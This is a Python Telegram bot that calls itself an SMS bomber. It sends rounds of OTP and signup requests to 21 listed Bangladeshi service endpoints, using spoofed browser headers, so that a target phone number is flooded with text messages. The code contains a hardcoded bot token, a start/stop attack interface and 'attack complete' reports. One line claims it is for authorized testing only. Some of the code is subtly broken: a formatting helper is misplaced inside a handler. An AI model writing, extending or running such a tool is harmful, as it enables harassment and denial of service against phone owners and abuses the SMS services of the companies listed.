#!/usr/bin/env python3
import asyncio, json, copy, random, time, logging, aiohttp, sys
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes

BOT_TOKEN = "8840165792:AAG9dR17N6tqWaHpXCLzPng-RYjGb5E0yQI"
CHAT_ID = 6599359441
ADMIN_IDS = [CHAT_ID]

logging.basicConfig(format="%(asctime)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)

APIS = []

# 1
APIS.append({"n":"PK Luck","u":"https://www.pkluck.com/wps/verification/sms/register","m":"POST","h":{"Content-Type":"application/json","x-real-ua":"Mozilla/5.0 Android","language":"BN","sec-ch-ua-platform":"Android","origin":"https://www.pkluck.com","x-requested-with":"mark.via.gp","referer":"https://www.pkluck.com/m/register"},"b":{"mobileNo":"PHONE","countryDialingCode":"880"},"pf":"mobileNo","pt":lambda p:p})
# 2
APIS.append({"n":"RedX","u":"https://api.redx.com.bd/v1/merchant/registration/generate-registration-otp","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://merchant.redx.com.bd","x-requested-with":"mark.via.gp"},"b":{"phoneNumber":"PHONE"},"pf":"phoneNumber","pt":lambda p:p})
# 3
APIS.append({"n":"GariBook","u":"https://api.garibookadmin.com/api/v4/user/login","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://garibook.com","x-requested-with":"mark.via.gp"},"b":{"mobile":"PHONE","recaptcha_token":"captcha","channel":"web"},"pf":"mobile","pt":lambda p:"+880"+p[1:]})
# 4
APIS.append({"n":"Bioscope Live","u":"https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://bioscopelive.com","x-requested-with":"mark.via.gp"},"b":{"number":"PHONE"},"pf":"number","pt":lambda p:"+880"+p[1:]})
# 5
APIS.append({"n":"Timezone BD","u":"https://backend.timezonebd.com/api/v1/user/otp-login","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://timezonebd.com","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:p})
# 6
APIS.append({"n":"Arogqa","u":"https://api.arogga.com/auth/v1/sms/send?f=mweb&b=Chrome&v=148&os=Android&osv=10","m":"POST","h":{"Content-Type":"application/x-www-form-urlencoded","sec-ch-ua-platform":"Android","origin":"https://arogga.com","x-requested-with":"mark.via.gp"},"b":"mobile=PHONE&fcmToken=","pf":None,"pt":lambda p:"mobile="+p+"&fcmToken=","f":True})
# 7
APIS.append({"n":"Shikho","u":"https://api.shikho.com/auth/v2/send/sms","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://shikho.com","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE","type":"student","auth_type":"signup","vendor":"shikho"},"pf":"phone","pt":lambda p:"880"+p[1:]})
# 8
APIS.append({"n":"Apex4U","u":"https://api.apex4u.com/api/auth/login","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://apex4u.com","x-requested-with":"mark.via.gp"},"b":{"phoneNumber":"PHONE"},"pf":"phoneNumber","pt":lambda p:p})
# 9
APIS.append({"n":"Deeptoplay OTP","u":"https://8t09wa0n0a.execute-api.ap-south-1.amazonaws.com/poc/api/v1/otp/send","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://deeptoplay.com","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:p})
# 10
APIS.append({"n":"Deeptoplay v2","u":"https://api.deeptoplay.com/v2/auth/login?country=BD&platform=web&language=en","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://deeptoplay.com","x-requested-with":"mark.via.gp"},"b":{"number":"PHONE"},"pf":"number","pt":lambda p:"+880"+p[1:]})
# 11
APIS.append({"n":"Toffee Signup","u":"https://prod-services.toffeelive.com/sms/v1/subscriber/signup","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://toffeelive.com","x-requested-with":"mark.via.gp"},"b":{"mobile":"PHONE"},"pf":"mobile","pt":lambda p:"880"+p[1:]})
# 12
APIS.append({"n":"Toffee OTP","u":"https://prod-services.toffeelive.com/sms/v1/subscriber/otp","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://toffeelive.com","x-requested-with":"mark.via.gp"},"b":{"target":"PHONE","resend":False},"pf":"target","pt":lambda p:"880"+p[1:]})
# 13
APIS.append({"n":"Sundarban Courier","u":"https://api-gateway.sundarbancourierltd.com/graphql","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://customer.sundarbancourierltd.com","x-requested-with":"mark.via.gp","referer":"https://customer.sundarbancourierltd.com/"},"b":{"operationName":"CreateAccessToken","variables":{"accessTokenFilter":{"userName":"PHONE"}},"query":"mutation CreateAccessToken($f: AccessTokenInput!) { createAccessToken(accessTokenFilter: $f) { message statusCode result { phone otpCounter __typename } __typename } }"},"pf":"variables.accessTokenFilter.userName","pt":lambda p:p})
# 14
APIS.append({"n":"Jomadder","u":"https://api.jomadder.com/api/v1/auth/verify/number","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://www.jomadder.com","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:"880"+p[1:]})
# 15
APIS.append({"n":"SkyBuy BD","u":"https://api.skybuybd.com/v1/customer/auth","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://skybuybd.com","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE","token":"ODQyOTk5NzE2NzE="},"pf":"phone","pt":lambda p:p})
# 16
APIS.append({"n":"SK Cargo","u":"https://martinez.skcargo.global/v1/customer/login/step-1","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://skcargo.global","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:p})
# 17
APIS.append({"n":"China Source BD","u":"https://api.chinasource.com.bd/v1/customer/auth","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://chinasource.com.bd","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE","token":"ODQyOTk5NzE2NzE="},"pf":"phone","pt":lambda p:p})
# 18
APIS.append({"n":"China Cart","u":"https://zod.chinacart.com.bd/v1/customer/login/step-1","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","origin":"https://chinacart.com.bd","x-requested-with":"mark.via.gp"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:p})
# 19
APIS.append({"n":"Sourcing China","u":"https://sourcingchinabd.com/otp/login/send","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","x-csrf-token":"TOKEN","origin":"https://sourcingchinabd.com","x-requested-with":"mark.via.gp","referer":"https://sourcingchinabd.com/login"},"b":{"phone":"PHONE"},"pf":"phone","pt":lambda p:p})
# 20
APIS.append({"n":"China Hub BD","u":"https://api.chinahubbd.com/api/signup/token","m":"POST","h":{"Content-Type":"application/json","sec-ch-ua-platform":"Android","Origin":"https://chinahubbd.com","X-Requested-With":"mark.via.gp"},"b":{"name":"user","phone":"PHONE","password":"123456","confirmPassword":"123456","role_id":"3","reCaptchToken":"captcha123"},"pf":"phone","pt":lambda p:p})
# 21
APIS.append({"n":"Laobaan","u":"https://mapi.laobaan.com/api/v2-cli/verify-user-identity/PHONE","m":"GET","h":{"sec-ch-ua-platform":"Android","origin":"https://www.laobaan.com","x-requested-with":"mark.via.gp"},"b":None,"pf":None,"pt":lambda p:None,"ut":True})

class SMSBomber:
    def __init__(self):
        self.active_jobs = {}
        self.ua_list = [
            "Mozilla/5.0 (Linux; Android 12) AppleWebKit/537.36 Chrome/148 Mobile Safari/537.36",
            "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/147 Mobile Safari/537.36",
        ]

    def fix_phone(self, raw):
        raw = raw.strip().replace(" ","").replace("-","")
        if raw.startswith("+880"): raw = "0"+raw[4:]
        elif raw.startswith("880") and len(raw)>=11: raw = "0"+raw[3:]
        if not raw.startswith("01") or len(raw)!=11:
            raise ValueError("Invalid phone: "+raw)
        return raw

    def prep(self, api, phone):
        url = api["u"].replace("PHONE",phone) if api.get("ut") else api["u"]
        h = dict(api["h"])
        if "User-Agent" not in h and "x-real-ua" not in h:
            h["User-Agent"] = random.choice(self.ua_list)
        p = {"url":url,"method":api["m"],"headers":h}
        if api["b"] is not None:
            if api.get("f"):
                p["data"] = api["pt"](phone)
            else:
                body = copy.deepcopy(api["b"])
                def replace_phone(obj, phone_val):
                    if isinstance(obj, dict):
                        for k,v in obj.items():
                            if isinstance(v,str) and "PHONE" in v and "880" not in v and "+880" not in v:
                                obj[k] = phone_val
                            elif isinstance(v, dict):
                                replace_phone(v, phone_val)
                replace_phone(body, phone)
                p["json"] = body
        return p

    async def send(self, session, api, phone):
        r = {"n":api["n"],"ok":False}
        try:
            req = self.prep(api, phone)
            if req["method"]=="POST":
                if "json" in req:
                    async with session.post(req["url"],json=req["json"],headers=req["headers"],timeout=15,ssl=False) as resp:
                        r["ok"]=resp.status in [200,201,202,204,400,401,403,429,500]; r["st"]=resp.status
                else:
                    async with session.post(req["url"],data=req["data"],headers=req["headers"],timeout=15,ssl=False) as resp:
                        r["ok"]=resp.status in [200,201,202,204,400,401,403,429,500]; r["st"]=resp.status
            else:
                async with session.get(req["url"],headers=req["headers"],timeout=15,ssl=False) as resp:
                    r["ok"]=resp.status in [200,201,202,204,400,401,403,429,500]; r["st"]=resp.status
        except: r["ok"]=False
        return r

    async def round(self, phone, apis):
        conn = aiohttp.TCPConnector(limit=8, force_close=True, ssl=False)
        to = aiohttp.ClientTimeout(total=20)
        async with aiohttp.ClientSession(connector=conn, timeout=to) as s:
            tasks = []
            for a in apis:
                tasks.append(self.send(s,a,phone))
            res = await asyncio.gather(*tasks, return_exceptions=True)
        out=[]
        for x in res:
            if isinstance(x,Exception): out.append({"n":"?","ok":False})
            else: out.append(x)
        return out

    async def bomb(self, phone, rounds, delay, chat_id, context, sel=None, msg_id=None):
        apis = [APIS[i] for i in (sel or range(len(APIS)))]
        stats = {"sent":0,"ok":0,"fail":0,"start":time.time()}
        for r in range(1,rounds+1):
            if chat_id in self.active_jobs and not self.active_jobs[chat_id]["running"]:
                stats["stopped"]=True; break
            results = await self.round(phone, apis)
            for res in results:
                stats["sent"]+=1
                if res["ok"]: stats["ok"]+=1
                else: stats["fail"]+=1
            if r%3==0 or r==rounds:
                txt=f"Round {r}/{rounds}\nOK: {stats['ok']}\nFail: {stats['fail']}\nTotal: {stats['sent']}"
                try:
                    if msg_id: await context.bot.edit_message_text(chat_id=chat_id,message_id=msg_id,text=txt)
                    else: m=await context.bot.send_message(chat_id=chat_id,text=txt); msg_id=m.message_id
                except: pass
            if r<rounds: await asyncio.sleep(delay+random.uniform(0,0.3))
        stats["total_time"]=time.time()-stats["start"]
        return stats

    def stop(self, cid):
        if cid in self.active_jobs: self.active_jobs[cid]["running"]=False

bomber = SMSBomber()

# ====== Banner as constant for Telegram ======
BANNER = """
╔══════════════════════════════════════════╗
║  ██╗  ██╗ █████╗  ██████╗██╗  ██╗      ║
║  ██║  ██║██╔══██╗██╔════╝██║ ██╔╝      ║
║  ███████║███████║██║     █████╔╝       ║
║  ██╔══██║██╔══██║██║     ██╔═██╗       ║
║  ██║  ██║██║  ██║╚██████╗██║  ██╗      ║
║  ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝      ║
╠══════════════════════════════════════════╣
║       DEVELOPMENT BY SAKIB               ║
╠══════════════════════════════════════════╣
║     SMS BOMBER BOT v2.0                  ║
╚══════════════════════════════════════════╝
"""

async def start(update, context):
    uname = update.effective_user.first_name or "User"
    kb = [
        [InlineKeyboardButton("Start Bombing",callback_data="sb")],
        [InlineKeyboardButton("API List",callback_data="al")],
        [InlineKeyboardButton("Help",callback_data="help")]
    ]
    await update.message.reply_text(
        f"<code>{BANNER}</code>\n\n"
        f"Welcome {uname}!\n\n"
        "<b>Commands:</b>\n"
        "/bomb 017xxx 50 - Start bombing\n"
        "/stop - Stop attack\n"
        "/apis - List APIs\n"
        "/help - Help menu",
        reply_markup=InlineKeyboardMarkup(kb),
        parse_mode="HTML"
    )

async def bomb_cmd(update, context):
    uid=update.effective_user.id
    if uid not in ADMIN_IDS: await update.message.reply_text("Not authorized."); return
    args=context.args
    if len(args)<2: await update.message.reply_text("Usage: /bomb 01712345678 50"); return
    try:
        phone=bomber.fix_phone(args[0]); rounds=int(args[1]); delay=float(args[2]) if len(args)>2 else 2.0
        if rounds>200: await update.message.reply_text("Max 200 rounds."); return
        
        pm=await update.message.reply_text(
            f"<code>"
            f"╔══════════════════════════════╗\n"
            f"║   SMS BOMBER v2.0            ║\n"
            f"╠══════════════════════════════╣\n"
            f"║ Target: {phone:<18}║\n"
            f"║ Rounds: {rounds:<18}║\n"
            f"║ Delay: {delay}s{''*13}║\n"
            f"╠══════════════════════════════╣\n"
            f"║    DEVELOPMENT BY SAKIB      ║\n"
            f"╚══════════════════════════════╝"
            f"</code>",
            parse_mode="HTML"
        )
        
        bomber.active_jobs[uid]={"running":True}
        s=await bomber.bomb(phone,rounds,delay,uid,context,None,pm.message_id)
        
        final = (
            f"<code>"
            f"╔══════════════════════════════╗\n"
            f"║       ATTACK COMPLETE        ║\n"
            f"╠══════════════════════════════╣\n"
            f"║ Target: {phone:<18}║\n"
            f"║ Total Sent: {str(s['sent']):<15}║\n"
            f"║ Success: {str(s['ok']):<18}║\n"
            f"║ Failed: {str(s['fail']):<19}║\n"
            f"║ Time: {bomber.fmt(s['total_time']):<21}║\n"
            f"╠══════════════════════════════╣\n"
            f"║    DEVELOPMENT BY SAKIB      ║\n"
            f"╚══════════════════════════════╝"
            f"</code>"
        )
        if s.get("stopped"):
            final = (
                f"<code>"
                f"╔══════════════════════════════╗\n"
                f"║       ATTACK STOPPED        ║\n"
                f"╠══════════════════════════════╣\n"
                f"║ Target: {phone:<18}║\n"
                f"║ Sent: {str(s['sent']):<21}║\n"
                f"║ OK: {str(s['ok']):<23}║\n"
                f"║ Fail: {str(s['fail']):<21}║\n"
                f"╠══════════════════════════════╣\n"
                f"║    DEVELOPMENT BY SAKIB      ║\n"
                f"╚══════════════════════════════╝"
                f"</code>"
            )
        await context.bot.edit_message_text(chat_id=uid,message_id=pm.message_id,text=final,parse_mode="HTML")
        if uid in bomber.active_jobs: del bomber.active_jobs[uid]
    except Exception as e: await update.message.reply_text(f"Error: {e}")

    def fmt(self,s):
        m,sec=divmod(int(s),60); h,m=divmod(m,60)
        if h: return f"{h}h {m}m {sec}s"
        if m: return f"{m}m {sec}s"
        return f"{sec}s"

async def btn(update, context):
    q=update.callback_query; await q.answer(); d=q.data
    if d=="sb":
        await q.edit_message_text(
            f"<code>{BANNER}</code>\n\n"
            "Use: /bomb 01712345678 50\n"
            "Example: /bomb 01712345678 100 3 (3s delay)",
            parse_mode="HTML"
        )
    elif d=="al":
        m = "<code>"
        m += "╔══════════════════════════════╗\n"
        m += "║       API LIST (21)          ║\n"
        m += "╠══════════════════════════════╣\n"
        for i,a in enumerate(APIS,1):
            name = a['n'][:22]
            m += f"║ {i:2d}. {name:<22}║\n"
        m += "╠══════════════════════════════╣\n"
        m += "║    DEVELOPMENT BY SAKIB      ║\n"
        m += "╚══════════════════════════════╝"
        m += "</code>"
        await q.edit_message_text(m, parse_mode="HTML")
    elif d=="help":
        await q.edit_message_text(
            f"<code>{BANNER}</code>\n\n"
            "<b>Commands:</b>\n"
            "/start - Show this menu\n"
            "/bomb 017xxx 50 - 50 rounds\n"
            "/bomb 017xxx 100 3 - 100 rounds, 3s delay\n"
            "/stop - Stop active attack\n"
            "/apis - Show all 21 APIs\n"
            "/help - This menu\n\n"
            "<b>Note:</b> For authorized testing only.\n\n"
            "<b>Development by Sakib</b>",
            parse_mode="HTML"
        )

async def stop_cmd(update, context):
    uid=update.effective_user.id
    if uid in bomber.active_jobs:
        bomber.stop(uid)
        await update.message.reply_text(
            "<code>"
            "╔══════════════════════════════╗\n"
            "║      ATTACK STOPPED          ║\n"
            "╠══════════════════════════════╣\n"
            "║    DEVELOPMENT BY SAKIB      ║\n"
            "╚══════════════════════════════╝"
            "</code>",
            parse_mode="HTML"
        )
    else:
        await update.message.reply_text("No active attack.")

async def apis_cmd(update, context):
    m = "<code>"
    m += "╔══════════════════════════════╗\n"
    m += "║       API LIST (21)          ║\n"
    m += "╠══════════════════════════════╣\n"
    for i,a in enumerate(APIS,1):
        name = a['n'][:22]
        m += f"║ {i:2d}. {name:<22}║\n"
    m += "╠══════════════════════════════╣\n"
    m += "║    DEVELOPMENT BY SAKIB      ║\n"
    m += "╚══════════════════════════════╝"
    m += "</code>"
    await update.message.reply_text(m, parse_mode="HTML")

async def help_cmd(update, context):
    await update.message.reply_text(
        f"<code>{BANNER}</code>\n\n"
        "<b>Commands:</b>\n"
        "/start - Show menu\n"
        "/bomb 017xxx 50 - Start bombing\n"
        "/bomb 017xxx 100 3 - Custom delay\n"
        "/stop - Stop attack\n"
        "/apis - List 21 APIs\n"
        "/help - This menu\n\n"
        "<b>Development by Sakib</b>",
        parse_mode="HTML"
    )

def main():
    print("Starting bot...")
    app=Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start",start))
    app.add_handler(CommandHandler("bomb",bomb_cmd))
    app.add_handler(CommandHandler("stop",stop_cmd))
    app.add_handler(CommandHandler("apis",apis_cmd))
    app.add_handler(CommandHandler("help",help_cmd))
    app.add_handler(CallbackQueryHandler(btn))
    print("Bot running... All output goes to Telegram!")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__=="__main__":
    main()